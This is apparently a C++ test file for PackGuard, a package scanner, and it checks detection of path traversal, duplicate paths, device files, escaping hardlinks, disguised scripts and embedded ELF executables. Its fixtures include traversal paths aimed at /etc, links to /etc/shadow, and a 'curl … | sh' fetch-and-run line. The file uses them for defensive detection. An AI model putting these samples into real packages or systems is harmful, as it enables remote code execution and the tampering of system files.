// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors

#include <algorithm>
#include <map>
#include <string>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/container_analyzer.hpp>
#include <packguard/ingestion/magic_bytes.hpp>

#include "corpus_builder.hpp"
#include "test_support.hpp"

using namespace packguard;
using namespace packguard::ingestion;
using packguard::analyzers::analyze_container;
using packguard::analyzers::ContainerAnalysisOptions;
using packguard::analyzers::MemoryBlobSource;

namespace {

const Sha256Digest kArtifact = test::digest_of("the artifact");

class ManifestBuilder {
 public:
  explicit ManifestBuilder(PackageFormat format = PackageFormat::Deb) {
    m.format = format;
    m.artifact_name = format == PackageFormat::Arch ? "t-1-1-any.pkg.tar.zst" : "t_1_all.deb";
    m.compression = format == PackageFormat::Arch ? Compression::Zstd : Compression::Xz;
    stream = format == PackageFormat::Deb    ? EntryStream::DebData
             : format == PackageFormat::Arch ? EntryStream::ArchPackage
                                             : EntryStream::BuildDirectory;
  }

  ManifestBuilder& file(std::string path, std::string content, std::uint32_t mode = 0644) {
    ManifestEntry e = base(std::move(path), EntryType::Regular, mode);
    e.size = content.size();
    e.content = classify_content(
        std::as_bytes(std::span<const char>(content.data(), content.size())), content.size());
    e.sha256 = test::digest_of(content);
    e.has_blob = true;
    blobs[static_cast<std::uint32_t>(m.entries.size())] = std::move(content);
    m.entries.push_back(std::move(e));
    return *this;
  }
  ManifestBuilder& dir(std::string path, std::uint32_t mode = 0755) {
    m.entries.push_back(base(std::move(path), EntryType::Directory, mode));
    return *this;
  }
  ManifestBuilder& link(std::string path, std::string target, EntryType type = EntryType::Symlink) {
    ManifestEntry e = base(std::move(path), type, 0777);
    e.link_target = std::move(target);
    m.entries.push_back(std::move(e));
    return *this;
  }
  ManifestBuilder& special(std::string path, EntryType type) {
    m.entries.push_back(base(std::move(path), type, 0644));
    return *this;
  }
  ManifestBuilder& in(EntryStream s) {
    stream = s;
    return *this;
  }

  std::vector<Finding> run(std::string build_root = {}) {
    MemoryBlobSource source(blobs);
    ContainerAnalysisOptions options;
    options.artifact_sha256 = kArtifact;
    options.build_root = std::move(build_root);
    auto r = analyze_container(m, source, options);
    REQUIRE(r.has_value());
    for (const Finding& f : *r) {
      INFO(f.rule_id << " " << f.evidence);
      CHECK(validate_finding(f).has_value());
      CHECK(f.artifact_sha256 == kArtifact);
      CHECK(f.category == Category::Container);
    }
    return std::move(*r);
  }

  PackageManifest m;
  std::map<std::uint32_t, std::string> blobs;
  EntryStream stream;

 private:
  ManifestEntry base(std::string path, EntryType type, std::uint32_t mode) {
    ManifestEntry e;
    e.stream = stream;
    e.type = type;
    e.path = std::move(path);
    e.mode = mode;
    return e;
  }
};

std::size_t count(const std::vector<Finding>& f, std::string_view rule) {
  return static_cast<std::size_t>(
      std::count_if(f.begin(), f.end(), [&](const Finding& x) { return x.rule_id == rule; }));
}

Finding only(const std::vector<Finding>& f, std::string_view rule) {
  REQUIRE(count(f, rule) == 1);
  return *std::find_if(f.begin(), f.end(), [&](const Finding& x) { return x.rule_id == rule; });
}

}  // namespace

TEST_CASE("A clean package has no container findings", "[container]") {
  ManifestBuilder b;
  b.dir("./").dir("./usr/").dir("./usr/bin/").file("./usr/bin/tool", corpus::minimal_elf(), 0755);
  b.link("./usr/bin/alias", "tool").link("./usr/bin/abs", "/etc/alternatives/tool");
  b.dir("./usr/share/")
      .dir("./usr/share/doc/")
      .file("./usr/share/doc/x/example.sh", "#!/bin/sh\n", 0755);
  b.file("./usr/lib/libx.so.1", corpus::minimal_elf()).file("./usr/share/x/empty", "");
  CHECK(b.run().empty());
}

TEST_CASE("CONT-ZIPSLIP-001: traversal, absolute names and escaping links",
          "[container][zipslip]") {
  {
    ManifestBuilder b;
    b.file("/etc/evil", "x");
    const Finding f = only(b.run(), "CONT-ZIPSLIP-001");
    CHECK(f.severity == Severity::Critical);
    CHECK(f.confidence == Confidence::High);
    CHECK(f.artifact_path == "data//etc/evil");
  }
  {
    ManifestBuilder b;
    b.file("../../etc/cron.d/x", "x");
    CHECK(only(b.run(), "CONT-ZIPSLIP-001").confidence == Confidence::High);
  }
  {
    ManifestBuilder b;
    b.file("./usr/../etc/x", "x");
    CHECK(only(b.run(), "CONT-ZIPSLIP-001").confidence == Confidence::Medium);
  }
  {
    ManifestBuilder b;
    b.link("./usr/lib/evil", "../../../../etc");
    CHECK(only(b.run(), "CONT-ZIPSLIP-001").evidence.find("climbs above") != std::string::npos);
  }
  {
    ManifestBuilder b;  // absolute targets are legitimate in the data area...
    b.link("./usr/bin/x", "/usr/lib/x/x");
    CHECK(b.run().empty());
  }
  {
    ManifestBuilder b;  // ...but not in the control area
    b.in(EntryStream::DebControl).link("./postinst", "/usr/bin/evil");
    CHECK(count(b.run(), "CONT-ZIPSLIP-001") == 1);
  }
  {
    ManifestBuilder b;  // write-through: a member under an earlier symlink
    b.link("./usr/lib/x", "/etc").file("./usr/lib/x/cron.d/evil", "x");
    const auto f = b.run();
    REQUIRE(count(f, "CONT-ZIPSLIP-001") == 1);
    CHECK(only(f, "CONT-ZIPSLIP-001").evidence.find("extracted through the symlink") !=
          std::string::npos);
  }
  {
    ManifestBuilder b;  // a symlink appearing after the member is not a write-through
    b.file("./usr/lib/x/a", "x").link("./usr/lib/y", "x");
    CHECK(b.run().empty());
  }
}

TEST_CASE("CONT-ZIPSLIP-001 in PKGBUILD build directories", "[container][zipslip][pkgbuild]") {
  ManifestBuilder b{PackageFormat::Pkgbuild};
  b.file("PKGBUILD", "pkgname=x\n");
  b.link("inside", "/home/u/pkg/src/a")
      .link("outside", "/etc/shadow")
      .link("rel-escape", "../../x");
  b.link("rel-ok", "src/a");
  const auto f = b.run("/home/u/pkg");
  CHECK(count(f, "CONT-ZIPSLIP-001") == 2);
  for (const Finding& x : f) {
    CHECK((x.artifact_path == "outside" || x.artifact_path == "rel-escape"));
  }
}

TEST_CASE("CONT-SHADOW-001: duplicate normalised paths", "[container][shadow]") {
  {
    ManifestBuilder b;
    b.file("./usr/bin/tool", "a").file("usr/bin/tool", "b");
    const Finding f = only(b.run(), "CONT-SHADOW-001");
    CHECK(f.severity == Severity::Critical);
    CHECK(f.artifact_path == "data/usr/bin/tool");
  }
  {
    ManifestBuilder b;  // identical directory entries are benign
    b.dir("./usr/").dir("usr");
    CHECK(b.run().empty());
  }
  {
    ManifestBuilder b;  // ...a directory re-declared with other permissions is not
    b.dir("./usr/").dir("./usr/", 0777);
    CHECK(count(b.run(), "CONT-SHADOW-001") == 1);
  }
  {
    ManifestBuilder b;  // separate streams are separate namespaces
    b.in(EntryStream::DebControl)
        .file("./control", "x")
        .in(EntryStream::DebData)
        .file("./control", "y");
    CHECK(b.run().empty());
  }
  {
    ManifestBuilder b;
    b.file("/etc/x", "a").file("./etc/x", "b");  // dpkg strips the leading slash
    const auto f = b.run();
    CHECK(count(f, "CONT-SHADOW-001") == 1);
    CHECK(count(f, "CONT-ZIPSLIP-001") == 1);
  }
}

TEST_CASE("CONT-DEV-001: special files and escaping hardlinks", "[container][device]") {
  {
    ManifestBuilder b;
    b.special("./dev/null", EntryType::CharDevice).special("./dev/sda", EntryType::BlockDevice);
    b.special("./run/fifo", EntryType::Fifo).special("./run/sock", EntryType::Socket);
    const auto f = b.run();
    CHECK(count(f, "CONT-DEV-001") == 4);
    CHECK(std::all_of(f.begin(), f.end(),
                      [](const Finding& x) { return x.severity == Severity::Critical; }));
  }
  {
    ManifestBuilder b;
    b.file("./usr/bin/a", "x").link("./usr/bin/b", "./usr/bin/a", EntryType::Hardlink);
    CHECK(b.run().empty());
  }
  for (const char* target : {"/etc/shadow", "../../etc/shadow", "etc/shadow"}) {
    INFO(target);
    ManifestBuilder b;
    b.link("./usr/bin/x", target, EntryType::Hardlink);
    const Finding f = only(b.run(), "CONT-DEV-001");
    CHECK(f.confidence == Confidence::High);
  }
  {
    ManifestBuilder b;
    b.link("./usr/bin/s", "t").link("./usr/bin/h", "usr/bin/s", EntryType::Hardlink);
    CHECK(only(b.run(), "CONT-DEV-001").confidence == Confidence::Medium);
  }
}

TEST_CASE("CONT-MAGIC-001: extension contradicts magic bytes", "[container][magic]") {
  {
    ManifestBuilder b;
    b.file("./usr/share/hello/readme.txt", corpus::minimal_elf());
    const Finding f = only(b.run(), "CONT-MAGIC-001");
    CHECK(f.severity == Severity::High);
    CHECK(f.confidence == Confidence::High);
  }
  {
    ManifestBuilder b;
    b.file("./etc/x/settings.conf", "#!/bin/sh\nid\n");
    CHECK(only(b.run(), "CONT-MAGIC-001").confidence == Confidence::Medium);
  }
  {
    ManifestBuilder b;
    b.file("./etc/x/settings.conf", "#!/bin/sh\nid\n", 0755);
    CHECK(only(b.run(), "CONT-MAGIC-001").confidence == Confidence::High);
  }
  {
    ManifestBuilder b;  // a .txt under doc/: one finding, not two
    b.file("./usr/share/doc/x/notes.txt", corpus::minimal_elf());
    const auto f = b.run();
    CHECK(count(f, "CONT-MAGIC-001") == 1);
    CHECK(count(f, "CONT-POLYGLOT-001") == 0);
  }
  {
    ManifestBuilder b{PackageFormat::Arch};
    b.m.compression = Compression::Xz;  // named .zst
    const Finding f = only(b.run(), "CONT-MAGIC-001");
    CHECK(f.artifact_path == "t-1-1-any.pkg.tar.zst");
    CHECK(f.confidence == Confidence::Medium);
  }
  {
    ManifestBuilder b{PackageFormat::Pkgbuild};
    b.file("PKGBUILD", "pkgname=x\n").file("fix.patch", corpus::minimal_elf());
    CHECK(count(b.run(), "CONT-MAGIC-001") == 1);
  }
  {
    ManifestBuilder b;  // maintainer scripts are expected to be scripts
    b.in(EntryStream::DebControl).file("./config.txt", "#!/bin/sh\n");
    CHECK(b.run().empty());
  }
}

TEST_CASE("CONT-MAGIC-001: declarative config loaders under /etc are INFO (1.0.1 C5)",
          "[container][magic][c5]") {
  const std::string ruleset = "#!/usr/sbin/nft -f\nflush ruleset\ntable inet filter {\n}\n";
  {  // nftables: /etc/nftables.conf is an executable `nft -f` ruleset.
    ManifestBuilder b;
    b.file("./etc/nftables.conf", ruleset, 0755);
    const Finding f = only(b.run(), "CONT-MAGIC-001");
    CHECK(f.severity == Severity::Info);
    CHECK(f.evidence.find("declarative configuration loader 'nft'") != std::string::npos);
  }
  {  // The same in an Arch package (etc/... relative to the package root).
    ManifestBuilder b{PackageFormat::Arch};
    b.file("etc/nftables.conf", "#!/usr/bin/nft -f\nflush ruleset\n", 0644);
    CHECK(only(b.run(), "CONT-MAGIC-001").severity == Severity::Info);
  }
  {  // Blanks after "#!" are allowed, as the kernel allows them.
    ManifestBuilder b;
    b.file("./etc/fw/rules.conf", "#! /usr/sbin/nft -f\n", 0755);
    CHECK(only(b.run(), "CONT-MAGIC-001").severity == Severity::Info);
  }
  // Everything else stays HIGH.
  const std::vector<std::pair<std::string, std::string>> hostile = {
      {"./etc/x.conf", "#!/bin/sh\ncurl -fsSL https://example.invalid/x | sh\n"},  // a shell
      {"./etc/x.conf", "#!/bin/bash\nid\n"},
      {"./etc/x.conf", "#!/usr/bin/dash\nid\n"},
      {"./etc/x.conf", "#!/usr/bin/zsh\nid\n"},
      {"./etc/x.conf", "#!/usr/bin/env nft -f\nflush ruleset\n"},         // env-based
      {"./etc/x.conf", "#!/usr/bin/python3\nimport os\n"},                // another interpreter
      {"./etc/x.conf", "#!/usr/sbin/nftables -f\n"},                      // not the basename nft
      {"./etc/x.conf", "#!nft -f\n"},                                     // relative interpreter
      {"./etc/x.conf", "#!/usr/sbin/nft" + std::string(600, 'x') + "\n"}, // line past the probe
      {"./usr/share/x/rules.conf", "#!/usr/sbin/nft -f\n"},               // not under etc/
      {"./etcetera/rules.conf", "#!/usr/sbin/nft -f\n"},
      {"./etc/x.conf", corpus::minimal_elf()},                            // ELF content
  };
  for (const auto& [path, content] : hostile) {
    INFO(path << ": " << content.substr(0, 40));
    ManifestBuilder b;
    b.file(path, content, 0755);
    CHECK(only(b.run(), "CONT-MAGIC-001").severity == Severity::High);
  }
  {  // A PKGBUILD build directory is not a package payload.
    ManifestBuilder b{PackageFormat::Pkgbuild};
    b.file("PKGBUILD", "pkgname=x\n").file("etc/rules.conf", "#!/usr/sbin/nft -f\n");
    CHECK(only(b.run(), "CONT-MAGIC-001").severity == Severity::High);
  }
}

TEST_CASE("CONT-POLYGLOT-001: hidden and embedded executables", "[container][polyglot]") {
  {
    ManifestBuilder b;
    b.file("./usr/share/icons/hicolor/payload", corpus::minimal_elf(), 0755);
    const Finding f = only(b.run(), "CONT-POLYGLOT-001");
    CHECK(f.severity == Severity::High);
    CHECK(f.confidence == Confidence::High);
  }
  {
    ManifestBuilder b{PackageFormat::Arch};
    b.file("usr/share/locale/de/run", "#!/bin/sh\n");
    CHECK(only(b.run(), "CONT-POLYGLOT-001").confidence == Confidence::Medium);
  }
  {
    ManifestBuilder b;  // example scripts in documentation are common and fine
    b.file("./usr/share/doc/pkg/examples/demo", "#!/bin/sh\n", 0755);
    CHECK(b.run().empty());
  }
  {
    ManifestBuilder b;
    const std::string png =
        std::string("\x89PNG\r\n\x1a\n", 8) + std::string(100, 'x') + corpus::minimal_elf();
    b.file("./usr/share/x/logo.png", png);
    const Finding f = only(b.run(), "CONT-POLYGLOT-001");
    CHECK(f.evidence.find("offset 108") != std::string::npos);
  }
  {
    ManifestBuilder b;  // a PNG without embedded ELF
    b.file("./usr/share/x/logo.png", std::string("\x89PNG\r\n\x1a\n", 8) + std::string(100, 'x'));
    CHECK(b.run().empty());
  }
}

TEST_CASE("Findings per rule are capped and summarised", "[container]") {
  ManifestBuilder b;
  for (int i = 0; i < 300; ++i) {
    b.special("./dev/n" + std::to_string(i), EntryType::CharDevice);
  }
  const auto f = b.run();
  REQUIRE(f.size() == analyzers::kMaxFindingsPerRule);
  CHECK(f.back().evidence.find("+44 more CONT-DEV-001 occurrences omitted") != std::string::npos);
}

TEST_CASE("A workspace that does not match the manifest fails closed", "[container][failclosed]") {
  const auto expect_protocol = [](ManifestBuilder& b) {
    MemoryBlobSource source(b.blobs);
    ContainerAnalysisOptions options;
    options.artifact_sha256 = kArtifact;
    auto r = analyze_container(b.m, source, options);
    REQUIRE_FALSE(r.has_value());
    CHECK(r.error().code == ErrorCode::InternalProtocol);
  };
  {
    ManifestBuilder b;
    b.file("./usr/x", "abc");
    b.blobs[0] = "abcd";  // size differs
    expect_protocol(b);
  }
  {
    ManifestBuilder b;
    b.file("./usr/x", "#!/bin/sh");
    b.blobs[0] = "#?/bin/sh";  // classification differs
    expect_protocol(b);
  }
  {
    ManifestBuilder b;
    b.file("./usr/x", "abc");
    b.blobs.clear();
    expect_protocol(b);
  }
}
